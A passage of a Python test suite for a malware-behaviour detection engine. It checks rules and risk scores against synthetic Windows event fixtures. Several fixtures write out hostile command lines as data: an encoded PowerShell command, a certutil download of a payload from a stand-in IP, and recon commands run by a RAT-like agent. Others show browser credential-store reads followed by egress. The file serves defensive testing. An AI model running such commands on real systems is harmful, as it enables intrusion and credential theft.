from __future__ import annotations

from concurrent.futures import ThreadPoolExecutor
from datetime import datetime, timedelta, timezone
from pathlib import Path
from threading import Barrier

import pytest
from fastapi.testclient import TestClient

from localrun.db import SessionLocal
from localrun.detection import analyze
from localrun.main import app
from localrun.models import Analysis, NormalizedEvent, SandboxRun
from localrun.schemas import EventCreate
from localrun.service import store_analysis
from localrun.yara import engine as yara_module

START = datetime(2026, 8, 21, 12, 0, tzinfo=timezone.utc)


def event(seconds: float, category: str, action: str, *, pid: int | None = None, ppid: int | None = None, name: str | None = None, path: str | None = None, target: str | None = None, domain: str | None = None, dst_ip: str | None = None, dst_port: int | None = None, protocol: str | None = None, sha256: str | None = None, detail: str | None = None) -> EventCreate:
    return EventCreate(
        timestamp=START + timedelta(seconds=seconds), source="synthetic-test", category=category, action=action,
        process_pid=pid, process_ppid=ppid, process_name=name, process_path=path, target=target,
        domain=domain, dst_ip=dst_ip, dst_port=dst_port, protocol=protocol, sha256=sha256, detail=detail,
    )


def suspicious_events() -> list[EventCreate]:
    digest = "a" * 64
    dropped = r"C:\Users\analyst\AppData\Roaming\updater.exe"
    return [
        event(0, "process", "create", pid=100, ppid=50, name="winword.exe", path=r"C:\Program Files\Microsoft Office\winword.exe", target="winword.exe document.docx"),
        event(1, "process", "create", pid=200, ppid=100, name="powershell.exe", path=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", target="powershell.exe -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA="),
        event(2, "file", "create", pid=200, name="powershell.exe", target=dropped, sha256=digest),
        event(3, "process", "create", pid=300, ppid=200, name="updater.exe", path=dropped, target=f'"{dropped}" --background'),
        event(4, "registry", "modify", pid=300, name="updater.exe", target=r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run\Updater", detail=f'{{"data":"{dropped}"}}'),
        event(5, "dns", "query", pid=300, name="updater.exe", domain="telemetry.invalid", target="telemetry.invalid", protocol="dns"),
        event(8, "network", "connect", pid=300, name="updater.exe", domain="telemetry.invalid", dst_ip="203.0.113.50", dst_port=8443, protocol="tcp"),
        event(9, "service", "create", pid=300, name="updater.exe", target=dropped),
        event(10, "task", "create", pid=300, name="updater.exe", target=r"\UpdaterCheck"),
        event(20, "file", "delete", pid=300, name="updater.exe", target=dropped),
    ]


def benign_events() -> list[EventCreate]:
    return [
        event(0, "process", "create", pid=500, ppid=50, name="notepad.exe", path=r"C:\Windows\System32\notepad.exe", target="notepad.exe notes.txt"),
        event(1, "file", "create", pid=500, name="notepad.exe", target=r"C:\Users\analyst\Documents\notes.txt"),
        event(2, "registry", "modify", pid=500, name="notepad.exe", target=r"HKCU\Software\LocalRunTest\RecentFile"),
        event(5, "network", "connect", pid=500, name="notepad.exe", dst_ip="192.0.2.10", dst_port=443, protocol="tcp"),
    ]


def create_analysis(name: str, rows: list[EventCreate]) -> int:
    with SessionLocal() as db:
        return store_analysis(db, name, "synthetic-test", rows).id


def rules_for(analysis_id: int) -> set[str]:
    with SessionLocal() as db:
        return {item.rule_id for item in analyze(db, analysis_id).findings}


def test_high_quality_rules_and_correlations():
    analysis_id = create_analysis("suspicious-detection-fixture", suspicious_events())
    rules = rules_for(analysis_id)
    assert {"POWERSHELL_ENCODED", "OFFICE_SHELL_CHILD", "PROC_APPDATA_EXEC", "FILE_APPDATA_DROP"} <= rules
    assert {"REG_PERSISTENCE", "SERVICE_CREATED", "TASK_CREATED"} <= rules
    assert {"FILE_DROP_EXECUTED", "DROPPED_EXEC_NETWORK", "DNS_NETWORK_CORRELATION"} <= rules


def test_process_risk_and_explainable_verdict():
    analysis_id = create_analysis("risk-score-fixture", suspicious_events())
    with SessionLocal() as db:
        result = analyze(db, analysis_id)
    updater = next(item for item in result.process_risks if item.process_pid == 300)
    assert updater.score >= 60
    assert updater.score <= 100
    assert updater.sha256 == "a" * 64
    assert next(item for item in result.process_risks if item.process_pid == 200).sha256 is None
    assert any(reason["rule_id"] == "REG_PERSISTENCE" for reason in updater.reasons)
    assert result.verdict.score >= 60
    assert result.verdict.level in {"High risk", "Malicious-like behavior"}
    assert result.verdict.top_findings
    assert any(chain.score >= 60 for chain in result.chains)


def test_basic_normal_activity_is_not_high_risk():
    analysis_id = create_analysis("benign-detection-fixture", benign_events())
    with SessionLocal() as db:
        result = analyze(db, analysis_id)
    assert result.verdict.score < 40
    assert result.verdict.level in {"Clean / Low activity", "Noteworthy"}
    assert not any(item.severity in {"high", "critical"} for item in result.findings)


def test_temp_and_appdata_execution_rules_are_distinct():
    rows = [
        event(0, "process", "create", pid=610, name="temp-tool.exe", path=r"C:\Users\analyst\AppData\Local\Temp\temp-tool.exe"),
        event(1, "process", "create", pid=611, name="roaming-tool.exe", path=r"C:\Users\analyst\AppData\Roaming\roaming-tool.exe"),
    ]
    rules = rules_for(create_analysis("writable-path-fixture", rows))
    assert "PROC_TEMP_EXEC" in rules
    assert "PROC_APPDATA_EXEC" in rules


def test_duplicate_registry_noise_is_deduplicated_for_detection():
    rows = suspicious_events()
    rows.append(event(4.01, "registry", "modify", pid=300, name="updater.exe", target=r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run\Updater"))
    analysis_id = create_analysis("duplicate-fixture", rows)
    with SessionLocal() as db:
        result = analyze(db, analysis_id)
    assert result.raw_event_count == 11
    assert result.normalized_event_count == 10
    assert sum(item.rule_id == "REG_PERSISTENCE" for item in result.findings) == 1


def test_registry_persistence_matching_ignores_service_configuration_noise():
    rows = [
        event(0, "process", "create", pid=700, name="svchost.exe", path=r"C:\Windows\System32\svchost.exe"),
        event(1, "registry", "modify", pid=700, name="svchost.exe", target=r"System\CurrentControlSet\Services\Tcpip\Parameters", detail='{"value_name":"DhcpNameServer"}'),
        event(2, "registry", "modify", pid=700, name="svchost.exe", target=r"System\CurrentControlSet\Services\ExampleSvc", detail='{"value_name":"ImagePath"}'),
    ]
    analysis_id = create_analysis("precise-registry-persistence-fixture", rows)
    with SessionLocal() as db:
        result = analyze(db, analysis_id)
    persistence = [item for item in result.findings if item.rule_id == "REG_PERSISTENCE"]
    assert len(persistence) == 1
    assert persistence[0].target.endswith("ExampleSvc")
    assert persistence[0].severity == "medium"


def test_repeated_persistence_and_normal_network_do_not_create_critical_chain():
    rows = [
        event(0, "process", "create", pid=710, name="chrome.exe", path=r"C:\Program Files\Google\Chrome\chrome.exe"),
        *[
            event(1 + index / 100, "registry", "modify", pid=710, name="chrome.exe", target=r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run", detail='{"value_name":"ChromeAutoLaunch"}')
            for index in range(20)
        ],
        event(2, "network", "connect", pid=710, name="chrome.exe", dst_ip="142.250.184.14", dst_port=443, protocol="tcp"),
    ]
    analysis_id = create_analysis("registry-network-false-positive-fixture", rows)
    with SessionLocal() as db:
        result = analyze(db, analysis_id)
    persistence = [item for item in result.findings if item.rule_id == "REG_PERSISTENCE"]
    assert len(persistence) == 1
    assert persistence[0].evidence["occurrence_count"] > 1
    assert not result.chains
    assert result.verdict.score < 40


def test_detection_cache_updates_when_live_events_arrive():
    analysis_id = create_analysis("live-update-fixture", benign_events())
    with SessionLocal() as db:
        before = analyze(db, analysis_id)
        assert analyze(db, analysis_id) is before
        db.add(NormalizedEvent(
            analysis_id=analysis_id, timestamp=START + timedelta(seconds=30), source="native-agent",
            category="process", action="create", process_pid=900, process_ppid=50,
            process_name="powershell.exe", process_path=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            target="powershell.exe -enc SQBFAFgA", detail=None, protocol=None, src_ip=None, src_port=None,
            dst_ip=None, dst_port=None, domain=None, md5=None, sha1=None, sha256=None, raw_json=None,
        ))
        db.commit()
        after = analyze(db, analysis_id)
        assert after is not before
    assert after.raw_event_count == before.raw_event_count + 1
    assert any(item.rule_id == "POWERSHELL_ENCODED" for item in after.findings)


def test_concurrent_analysis_requests_share_one_cached_result():
    analysis_id = create_analysis("single-flight-cache-fixture", suspicious_events())
    barrier = Barrier(5)

    def run_analysis():
        with SessionLocal() as db:
            barrier.wait()
            return analyze(db, analysis_id)

    with ThreadPoolExecutor(max_workers=5) as pool:
        results = list(pool.map(lambda _index: run_analysis(), range(5)))
    assert len({id(result) for result in results}) == 1


def test_triage_api_endpoints_and_old_analysis_compatibility():
    suspicious_id = create_analysis("api-suspicious-fixture", suspicious_events())
    old_id = create_analysis("old-analysis-fixture", benign_events())
    with TestClient(app) as client:
        findings = client.get(f"/api/analyses/{suspicious_id}/findings", params={"severity": "high,critical"})
        assert findings.status_code == 200
        assert findings.json()["items"]
        finding_id = findings.json()["items"][0]["id"]
        assert client.get(f"/api/analyses/{suspicious_id}/findings/{finding_id}").status_code == 200
        assert client.get(f"/api/analyses/{suspicious_id}/verdict").json()["score"] >= 60
        assert client.get(f"/api/analyses/{suspicious_id}/chains").json()
        assert client.get(f"/api/analyses/{suspicious_id}/process-risk").json()
        assert client.get(f"/api/analyses/{suspicious_id}/iocs").json()
        assert client.get(f"/api/analyses/{suspicious_id}/events", params={"process_pid": 300}).status_code == 200
        old_verdict = client.get(f"/api/analyses/{old_id}/verdict")
        assert old_verdict.status_code == 200
        assert old_verdict.json()["score"] < 40


def test_combined_triage_matches_backward_compatible_endpoints():
    analysis_id = create_analysis("combined-triage-fixture", suspicious_events())
    with TestClient(app) as client:
        combined = client.get(f"/api/analyses/{analysis_id}/triage").json()
        findings = client.get(f"/api/analyses/{analysis_id}/findings", params={"limit": 1000}).json()
        assert combined["findings"] == findings["items"]
        assert combined["finding_total"] == findings["total"]
        assert combined["verdict"] == client.get(f"/api/analyses/{analysis_id}/verdict").json()
        assert combined["chains"] == client.get(f"/api/analyses/{analysis_id}/chains").json()
        assert combined["process_risks"] == client.get(f"/api/analyses/{analysis_id}/process-risk").json()
        assert combined["iocs"] == client.get(f"/api/analyses/{analysis_id}/iocs").json()


def test_incremental_event_retrieval_uses_event_ids():
    analysis_id = create_analysis("incremental-events-fixture", suspicious_events())
    with TestClient(app) as client:
        all_rows = client.get(f"/api/analyses/{analysis_id}/events", params={"limit": 5000}).json()
        marker = all_rows[3]["id"]
        incremental = client.get(
            f"/api/analyses/{analysis_id}/events",
            params={"after_id": marker, "limit": 3},
        ).json()
        assert [row["id"] for row in incremental] == [row["id"] for row in all_rows[4:7]]
        assert all(row["id"] > marker for row in incremental)


def test_old_registry_noise_is_hidden_from_detection_but_raw_api_keeps_it():
    rows = benign_events() + [
        event(6, "registry", "create", pid=500, name="notepad.exe", target=r"HKCU\Software\Noise", detail='{"etw_event":"Registry/KCBCreate"}'),
        event(6.01, "registry", "create", pid=500, name="notepad.exe", target=r"HKCU\Software\Noise", detail='{"etw_event":"Registry/KCBCreate"}'),
    ]
    analysis_id = create_analysis("legacy-registry-noise-fixture", rows)
    with SessionLocal() as db:
        result = analyze(db, analysis_id)
    assert result.raw_event_count == len(rows)
    assert result.normalized_event_count == len(benign_events())
    with TestClient(app) as client:
        raw = client.get(f"/api/analyses/{analysis_id}/events", params={"category": "registry"}).json()
    assert len(raw) == 3


def signed_metadata(publisher: str = "Microsoft Corporation") -> str:
    return f'{{"signed":true,"signature_valid":"true","publisher":"{publisher}"}}'


def test_signed_system_sc_start_is_explainably_suppressed():
    rows = [
        event(0, "process", "create", pid=800, ppid=4, name="svchost.exe", path=r"C:\Windows\System32\svchost.exe", target="svchost.exe -k netsvcs"),
        event(.1, "process", "metadata", pid=800, name="svchost.exe", path=r"C:\Windows\System32\svchost.exe", detail=signed_metadata()),
        event(1, "process", "create", pid=801, ppid=800, name="sc.exe", path=r"C:\Windows\System32\sc.exe", target="sc.exe start wuauserv"),
        event(1.1, "process", "metadata", pid=801, name="sc.exe", path=r"C:\Windows\System32\sc.exe", detail=signed_metadata()),
    ]
    analysis_id = create_analysis("trusted-sc-start-fixture", rows)
    with SessionLocal() as db:
        result = analyze(db, analysis_id)
    assert not any(item.rule_id == "SERVICE_INTERACTIVE_CHILD" for item in result.findings)
    suppressed = next(item for item in result.suppressed_findings if item.rule_id == "SERVICE_INTERACTIVE_CHILD")
    assert "known Windows service" in (suppressed.suppressed_reason or "")
    assert next(item for item in result.process_risks if item.process_pid == 801).trust_score >= 80


def test_browser_dns_https_activity_stays_background():
    rows = [event(0, "process", "create", pid=820, name="chrome.exe", path=r"C:\Program Files\Google\Chrome\Application\chrome.exe", detail='{"signed":true,"signature_valid":"true","publisher":"Google LLC"}')]
    rows += [event(index / 10, "dns", "query", pid=820, name="chrome.exe", domain=f"cdn{index % 3}.example", protocol="dns") for index in range(1, 14)]
    rows += [event(2 + index / 10, "network", "connect", pid=820, name="chrome.exe", dst_ip=f"203.0.113.{index}", dst_port=443, protocol="tcp") for index in range(1, 5)]
    analysis_id = create_analysis("browser-background-fixture", rows)
    with SessionLocal() as db:
        result = analyze(db, analysis_id)
    assert result.verdict.score < 20
    assert not result.findings
    assert result.suppressed_findings


def test_idle_os_background_traffic_produces_zero_findings():
    digest = "b" * 64
    rows = [
        event(0, "process", "create", pid=840, ppid=4, name="services.exe", target="services.exe"),
        event(1, "process", "create", pid=841, ppid=840, name="svchost.exe", target="svchost.exe -k netsvcs -p"),
        event(2, "file", "create", pid=841, name="svchost.exe", target=r"C:\Windows\SoftwareDistribution\Download\install.exe", sha256=digest),
        event(3, "dns", "query", pid=841, name="svchost.exe", domain="update.microsoft.invalid", target="update.microsoft.invalid", protocol="dns"),
        event(5, "network", "connect", pid=841, name="svchost.exe", domain="update.microsoft.invalid", dst_ip="203.0.113.80", dst_port=443, protocol="tcp"),
    ]
    analysis_id = create_analysis("idle-os-background-fixture", rows)
    with SessionLocal() as db:
        result = analyze(db, analysis_id)
    assert not result.findings
    assert result.verdict.score == 0
    assert not result.category_signals
    suppressed_rules = {item.rule_id for item in result.suppressed_findings}
    assert "NEW_EXEC_HASH" in suppressed_rules
    hash_item = next(item for item in result.suppressed_findings if item.rule_id == "NEW_EXEC_HASH")
    assert hash_item.evidence["sha256"] == digest


def test_sample_tree_exec_hash_is_still_a_visible_finding():
    with SessionLocal() as db:
        result = analyze(db, create_analysis("sample-exec-hash-fixture", suspicious_events()))
    assert any(item.rule_id == "NEW_EXEC_HASH" for item in result.findings)


def test_runtime_dll_extraction_does_not_create_medium_verdict():
    rows = [
        event(0, "process", "create", pid=830, name="installer.exe", path=r"C:\Program Files\Vendor\installer.exe"),
        event(1, "file", "create", pid=830, name="installer.exe", target=r"C:\Users\User\AppData\Local\Temp\VCRUNTIME140.dll"),
        event(2, "file", "create", pid=830, name="installer.exe", target=r"C:\Users\User\AppData\Local\Temp\python312.dll"),
    ]
    analysis_id = create_analysis("runtime-dll-fixture", rows)
    with SessionLocal() as db:
        result = analyze(db, analysis_id)
    assert result.verdict.score < 20
    assert not result.findings
    runtime = next(item for item in result.suppressed_findings if item.rule_id == "FILE_TEMP_RUNTIME_DLL")
    assert runtime.evidence["occurrence_count"] == 2
    assert len(runtime.evidence["targets"]) == 2


def test_unsigned_appdata_and_masquerading_system_name_remain_high_signal():
    rows = [
        event(0, "process", "create", pid=840, name="virus-launcher.exe", path=r"C:\Users\User\AppData\Roaming\virus-launcher.exe", detail='{"signed":false,"signature_valid":"false"}'),
        event(1, "process", "create", pid=841, ppid=840, name="svchost.exe", path=r"C:\Users\User\AppData\svchost.exe", detail='{"signed":false,"signature_valid":"false"}'),
    ]
    analysis_id = create_analysis("masquerade-fixture", rows)
    with SessionLocal() as db:
        result = analyze(db, analysis_id)
    rules = {item.rule_id for item in result.findings}
    assert {"PROC_APPDATA_EXEC", "UNSIGNED_USER_EXEC", "SYSTEM_NAME_MASQUERADE"} <= rules
    assert next(item for item in result.process_risks if item.process_pid == 841).score >= 60
    assert result.root_process and result.root_process["pid"] in {840, 841}


def test_windows_root_binary_is_not_masqueraded():
    rows = [
        event(0, "process", "create", pid=980, ppid=612, name="explorer.exe", path=r"C:\Windows\explorer.exe", target="explorer.exe", detail='{"signed":true,"signature_valid":"true","publisher":"Microsoft Windows"}'),
        event(1, "process", "create", pid=985, ppid=980, name="explorer.exe", path=r"C:\Users\admin\AppData\Roaming\explorer.exe", target="explorer.exe", detail='{"signed":false,"signature_valid":"false"}'),
    ]
    analysis_id = create_analysis("windows-root-binary-fixture", rows)
    with SessionLocal() as db:
        result = analyze(db, analysis_id)
    legit = next(item for item in result.process_risks if item.process_pid == 980)
    assert "system_looking_filename_outside_windows" not in legit.suspicious_context
    assert legit.score < 20
    # A real masquerade from AppData is still flagged.
    fake = next(item for item in result.process_risks if item.process_pid == 985)
    assert "system_looking_filename_outside_windows" in fake.suspicious_context
    assert any(item.rule_id == "SYSTEM_NAME_MASQUERADE" and item.process_pid == 985 for item in result.findings)


def test_pathless_os_boot_chain_is_not_flagged_as_masquerade():
    """ETW that reports only image file names must not turn the whole OS into findings."""
    rows = [
        event(0, "process", "create", pid=512, ppid=4, name="smss.exe", path="smss.exe"),
        event(1, "process", "create", pid=700, ppid=512, name="wininit.exe", path="wininit.exe"),
        event(2, "process", "create", pid=844, ppid=700, name="services.exe", path="services.exe"),
        event(3, "process", "create", pid=868, ppid=700, name="lsass.exe", path="lsass.exe"),
        *[
            event(4 + index / 10, "process", "create", pid=1000 + index, ppid=844, name="svchost.exe", path="svchost.exe")
            for index in range(20)
        ],
    ]
    analysis_id = create_analysis("pathless-os-baseline-fixture", rows)
    with SessionLocal() as db:
        result = analyze(db, analysis_id)
    assert not any(item.rule_id == "SYSTEM_NAME_MASQUERADE" for item in result.findings)
    assert not any(item.score >= 40 for item in result.process_risks)
    assert result.verdict.score < 20
    # The boot chain must never be inferred as the analyzed sample.
    assert result.root_process is None
    # Ordinary OS processes collapse into the trusted tier instead of filling the tree.
    assert all(profile.display_class in {"trusted", "background"} for profile in result.process_profiles)


def test_systemapps_packaged_binary_is_not_masqueraded():
    """SearchApp.exe et al. live under Windows\\SystemApps -- a TrustedInstaller-
    protected OS directory, not a masquerade location."""
    rows = [
        event(0, "process", "create", pid=7292, ppid=988, name="searchapp.exe", path=r"C:\Windows\SystemApps\Microsoft.Windows.Search_cw5n1h2txyewy\SearchApp.exe", target=r'"C:\Windows\SystemApps\Microsoft.Windows.Search_cw5n1h2txyewy\SearchApp.exe" -ServerName:CortanaUI.AppX8z9r6jm96hw4bsbneegw0kyxx296wr9t.mca'),
    ]
    analysis_id = create_analysis("systemapps-searchapp-fixture", rows)
    with SessionLocal() as db:
        result = analyze(db, analysis_id)
    assert not any(item.rule_id == "SYSTEM_NAME_MASQUERADE" for item in result.findings)
    risk = next(item for item in result.process_risks if item.process_pid == 7292)
    assert "system_looking_filename_outside_windows" not in risk.suspicious_context
    assert risk.score < 20


def test_pathless_masquerade_still_caught_when_location_is_known():
    """A real dropped svchost.exe with a directory is still high signal."""
    rows = [
        event(0, "process", "create", pid=844, ppid=700, name="services.exe", path="services.exe"),
        event(1, "process", "create", pid=1000, ppid=844, name="svchost.exe", path="svchost.exe"),
        event(2, "process", "create", pid=1010, ppid=980, name="svchost.exe", path=r"C:\Users\admin\AppData\Roaming\svchost.exe", detail='{"signed":false,"signature_valid":"false"}'),
    ]
    analysis_id = create_analysis("pathless-vs-real-masquerade-fixture", rows)
    with SessionLocal() as db:
        result = analyze(db, analysis_id)
    flagged = [item for item in result.findings if item.rule_id == "SYSTEM_NAME_MASQUERADE"]
    assert len(flagged) == 1
    assert flagged[0].process_pid == 1010
    assert next(item for item in result.process_risks if item.process_pid == 1000).score < 20


def test_cross_pid_sample_chain_and_root_selection():
    analysis_id = create_analysis("cross-pid-root-fixture", suspicious_events())
    with TestClient(app) as client:
        response = client.put(f"/api/analyses/{analysis_id}/root-process", json={"process_pid": 200})
        assert response.status_code == 200
        triage = client.get(f"/api/analyses/{analysis_id}/triage").json()
    assert triage["root_process"]["pid"] == 200
    assert triage["root_process"]["inferred"] is False
    assert any(len(chain["processes"]) >= 2 for chain in triage["chains"])
    assert any(risk["sample_tree"] for risk in triage["process_risks"] if risk["process_pid"] == 300)


def test_yara_engine_is_optional_handles_broken_rules_and_caches(monkeypatch, tmp_path):
    scans = {"count": 0}

    class Match:
        rule = "Synthetic_Combination"
        tags = ["synthetic"]
        meta = {"description": "Synthetic defensive match", "severity": "high"}

    class Rules:
        def match(self, path, timeout):
            scans["count"] += 1
            data = Path(path).read_bytes()
            return [Match()] if all(value in data for value in (b"powershell", b"FromBase64String", b"Invoke-Expression")) else []

    class FakeYara:
        @staticmethod
        def compile(filepath):
            if "BROKEN" in Path(filepath).read_text(errors="ignore"): raise ValueError("invalid synthetic rule")
            return Rules()

    external = tmp_path / "rules"
    external.mkdir()
    (external / "valid.yar").write_text("rule Valid { condition: true }")
    (external / "broken.yar").write_text("BROKEN")
    sample = tmp_path / "sample.ps1"
    sample.write_bytes(b"powershell FromBase64String Invoke-Expression")
    monkeypatch.setattr(yara_module, "yara", FakeYara())
    engine = yara_module.YaraEngine(external)
    assert engine.status()["rules_loaded"] >= 1
    assert len(engine.status()["compilation_errors"]) == 1
    first = engine.scan_file(sample)
    count = scans["count"]
    assert first and first[0]["rule"] == "Synthetic_Combination"
    assert engine.scan_file(sample) == first
    assert scans["count"] == count


def test_shipped_yara_rules_all_compile():
    yara = pytest.importorskip("yara")
    rules_dir = Path(yara_module.__file__).with_name("rules")
    files = sorted([*rules_dir.glob("*.yar"), *rules_dir.glob("*.yara")])
    assert files, "expected at least one shipped YARA rule file"
    for path in files:
        yara.compile(filepath=str(path))


def test_multi_browser_credential_theft_then_egress_fires_and_correlates():
    rows = [
        event(0, "process", "create", pid=900, ppid=50, name="stealer.exe", path=r"C:\Users\analyst\AppData\Local\Temp\stealer.exe"),
        event(1, "file", "open_sensitive", pid=900, name="stealer.exe", target=r"C:\Users\analyst\AppData\Local\Google\Chrome\User Data\Default\Login Data"),
        event(1.5, "file", "open_sensitive", pid=900, name="stealer.exe", target=r"C:\Users\analyst\AppData\Local\Google\Chrome\User Data\Default\Cookies"),
        event(2, "file", "open_sensitive", pid=900, name="stealer.exe", target=r"C:\Users\analyst\AppData\Roaming\Mozilla\Firefox\Profiles\abc.default\key4.db"),
        event(3, "network", "connect", pid=900, name="stealer.exe", dst_ip="203.0.113.77", dst_port=4444, protocol="tcp"),
    ]
    analysis_id = create_analysis("multi-browser-stealer-fixture", rows)
    with SessionLocal() as db:
        result = analyze(db, analysis_id)
    rules = {item.rule_id for item in result.findings}
    assert {"CRED_BROWSER_STORE_ACCESS", "CRED_DPAPI_MASTERKEY_ACCESS", "CRED_MULTI_BROWSER_ENUM", "CRED_STORE_ACCESS_THEN_EGRESS"} <= rules
    multi = next(item for item in result.findings if item.rule_id == "CRED_MULTI_BROWSER_ENUM")
    assert multi.severity == "high"
    assert set(multi.evidence["families"]) == {"chromium", "firefox"}
    assert any(item.rule_id == "CRED_STORE_ACCESS_THEN_EGRESS" and item.category == "network" for item in result.findings)


def test_browser_reading_its_own_store_is_never_a_credential_finding():
    rows = [
        event(0, "process", "create", pid=950, ppid=50, name="chrome.exe", path=r"C:\Program Files\Google\Chrome\Application\chrome.exe"),
        event(1, "file", "open_sensitive", pid=950, name="chrome.exe", target=r"C:\Users\analyst\AppData\Local\Google\Chrome\User Data\Default\Cookies"),
        event(2, "file", "open_sensitive", pid=950, name="chrome.exe", target=r"C:\Users\analyst\AppData\Local\Google\Chrome\User Data\Default\Login Data"),
        event(3, "file", "open_sensitive", pid=950, name="chrome.exe", target=r"C:\Users\analyst\AppData\Local\Google\Chrome\User Data\Default\Cookies"),
    ]
    analysis_id = create_analysis("browser-own-store-access-fixture", rows)
    with SessionLocal() as db:
        result = analyze(db, analysis_id)
    rules = {item.rule_id for item in result.findings} | {item.rule_id for item in result.suppressed_findings}
    assert not any(rule_id.startswith("CRED_") for rule_id in rules)


def test_allowlisted_indexer_touching_credential_store_is_not_flagged():
    rows = [
        event(0, "process", "create", pid=960, ppid=4, name="searchindexer.exe", path=r"C:\Windows\System32\SearchIndexer.exe"),
        event(1, "file", "open_sensitive", pid=960, name="searchindexer.exe", target=r"C:\Users\analyst\AppData\Local\Google\Chrome\User Data\Default\Cookies"),
    ]
    analysis_id = create_analysis("indexer-credential-allowlist-fixture", rows)
    with SessionLocal() as db:
        result = analyze(db, analysis_id)
    rules = {item.rule_id for item in result.findings} | {item.rule_id for item in result.suppressed_findings}
    assert not any(rule_id.startswith("CRED_") for rule_id in rules)


def test_download_tool_drop_execute_correlation():
    rows = [
        event(0, "process", "create", pid=970, ppid=50, name="certutil.exe", path=r"C:\Windows\System32\certutil.exe", target=r"certutil.exe -urlcache -f http://198.51.100.4/payload.exe C:\Users\analyst\AppData\Local\Temp\payload.exe"),
        event(1, "file", "create", pid=970, name="certutil.exe", target=r"C:\Users\analyst\AppData\Local\Temp\payload.exe"),
        event(5, "process", "create", pid=971, ppid=50, name="payload.exe", path=r"C:\Users\analyst\AppData\Local\Temp\payload.exe"),
    ]
    analysis_id = create_analysis("download-drop-execute-fixture", rows)
    with SessionLocal() as db:
        result = analyze(db, analysis_id)
    rules = {item.rule_id for item in result.findings}
    assert "DOWNLOAD_DROP_EXECUTE" in rules


def test_rat_recurring_network_command_pattern_and_shell_child():
    rows = [
        event(0, "process", "create", pid=990, ppid=50, name="agent.exe", path=r"C:\Users\analyst\AppData\Local\Temp\agent.exe"),
        event(1, "network", "connect", pid=990, name="agent.exe", dst_ip="203.0.113.99", dst_port=4444, protocol="tcp"),
        event(2, "network", "receive", pid=990, name="agent.exe", dst_ip="203.0.113.99", dst_port=4444, protocol="tcp"),
        event(3, "process", "create", pid=991, ppid=990, name="cmd.exe", path=r"C:\Windows\System32\cmd.exe", target="cmd.exe /c whoami"),
        event(10, "network", "receive", pid=990, name="agent.exe", dst_ip="203.0.113.99", dst_port=4444, protocol="tcp"),
        event(11, "process", "create", pid=992, ppid=990, name="cmd.exe", path=r"C:\Windows\System32\cmd.exe", target="cmd.exe /c ipconfig"),
    ]
    analysis_id = create_analysis("rat-c2-pattern-fixture", rows)
    with SessionLocal() as db:
        result = analyze(db, analysis_id)
    rules = {item.rule_id for item in result.findings}
    assert {"NETWORK_PROCESS_SHELL_CHILD", "RECURRING_NETWORK_COMMAND_PATTERN"} <= rules


def test_signed_updater_regular_polling_beacon_is_not_a_visible_finding():
    rows = [
        event(0, "process", "create", pid=980, ppid=4, name="updater.exe", path=r"C:\Windows\System32\updater.exe", target="updater.exe"),
        event(0.1, "process", "metadata", pid=980, name="updater.exe", path=r"C:\Windows\System32\updater.exe", detail=signed_metadata()),
        event(1, "network", "connect", pid=980, name="updater.exe", dst_ip="203.0.113.90", dst_port=443, protocol="tcp"),
        event(5, "network", "connect", pid=980, name="updater.exe", dst_ip="203.0.113.90", dst_port=443, protocol="tcp"),
        event(9, "network", "connect", pid=980, name="updater.exe", dst_ip="203.0.113.90", dst_port=443, protocol="tcp"),
        event(13, "network", "connect", pid=980, name="updater.exe", dst_ip="203.0.113.90", dst_port=443, protocol="tcp"),
        event(17, "network", "connect", pid=980, name="updater.exe", dst_ip="203.0.113.90", dst_port=443, protocol="tcp"),
    ]
    analysis_id = create_analysis("signed-updater-beacon-fixture", rows)
    with SessionLocal() as db:
        result = analyze(db, analysis_id)
    assert not any(item.rule_id == "REGULAR_BEACON_INTERVAL" for item in result.findings)
    assert any(item.rule_id == "REGULAR_BEACON_INTERVAL" for item in result.suppressed_findings)


def test_sysmon_injection_events_fire_remote_thread_and_process_access_rules():
    rows = [
        event(0, "process", "create", pid=4200, ppid=50, name="loader.exe", path=r"C:\Users\analyst\AppData\Local\Temp\loader.exe"),
        event(1, "injection", "remote_thread", pid=4200, name="loader.exe", target="explorer.exe", detail='{"target_pid": 1500, "target_image": "explorer.exe"}'),
        event(2, "injection", "process_access", pid=4200, name="loader.exe", target="lsass.exe", detail='{"target_pid": 612, "target_image": "lsass.exe", "granted_access": "0x1410"}'),
    ]
    analysis_id = create_analysis("sysmon-injection-fixture", rows)
    with SessionLocal() as db:
        result = analyze(db, analysis_id)
    rules = {item.rule_id for item in result.findings}
    assert {"SYSMON_REMOTE_THREAD", "SYSMON_PROCESS_ACCESS_SENSITIVE"} <= rules


def test_av_edr_process_access_is_not_flagged_as_injection():
    rows = [
        event(0, "process", "create", pid=500, ppid=4, name="msmpeng.exe", path=r"C:\ProgramData\Microsoft\Windows Defender\Platform\4.18\MsMpEng.exe"),
        event(1, "injection", "process_access", pid=500, name="msmpeng.exe", target="lsass.exe", detail='{"target_pid": 612, "target_image": "lsass.exe", "granted_access": "0x1410"}'),
    ]
    analysis_id = create_analysis("av-edr-injection-allowlist-fixture", rows)
    with SessionLocal() as db:
        result = analyze(db, analysis_id)
    rules = {item.rule_id for item in result.findings} | {item.rule_id for item in result.suppressed_findings}
    assert "SYSMON_PROCESS_ACCESS_SENSITIVE" not in rules


def test_worm_self_replication_removable_drive_and_autorun_fixture():
    digest = "e" * 64
    rows = [
        event(0, "process", "create", pid=1100, ppid=50, name="worm.exe", path=r"C:\Users\analyst\AppData\Local\Temp\worm.exe", sha256=digest),
        event(1, "file", "create", pid=1100, name="worm.exe", target=r"E:\worm.exe", sha256=digest),
        event(2, "file", "create", pid=1100, name="worm.exe", target=r"E:\autorun.inf"),
    ]
    analysis_id = create_analysis("worm-self-replication-fixture", rows)
    with SessionLocal() as db:
        result = analyze(db, analysis_id)
    rules = {item.rule_id for item in result.findings}
    assert {"SELF_REPLICATION", "REMOVABLE_DRIVE_WRITE", "AUTORUN_INF_DROP"} <= rules
    worm_signal = next(item for item in result.category_signals if item.category == "worm")
    assert worm_signal.confidence > 0
    assert "SELF_REPLICATION" in worm_signal.contributing_rules


def test_existing_executable_modified_fixture():
    rows = [
        event(0, "process", "create", pid=1200, ppid=50, name="infector.exe", path=r"C:\Users\analyst\AppData\Local\Temp\infector.exe"),
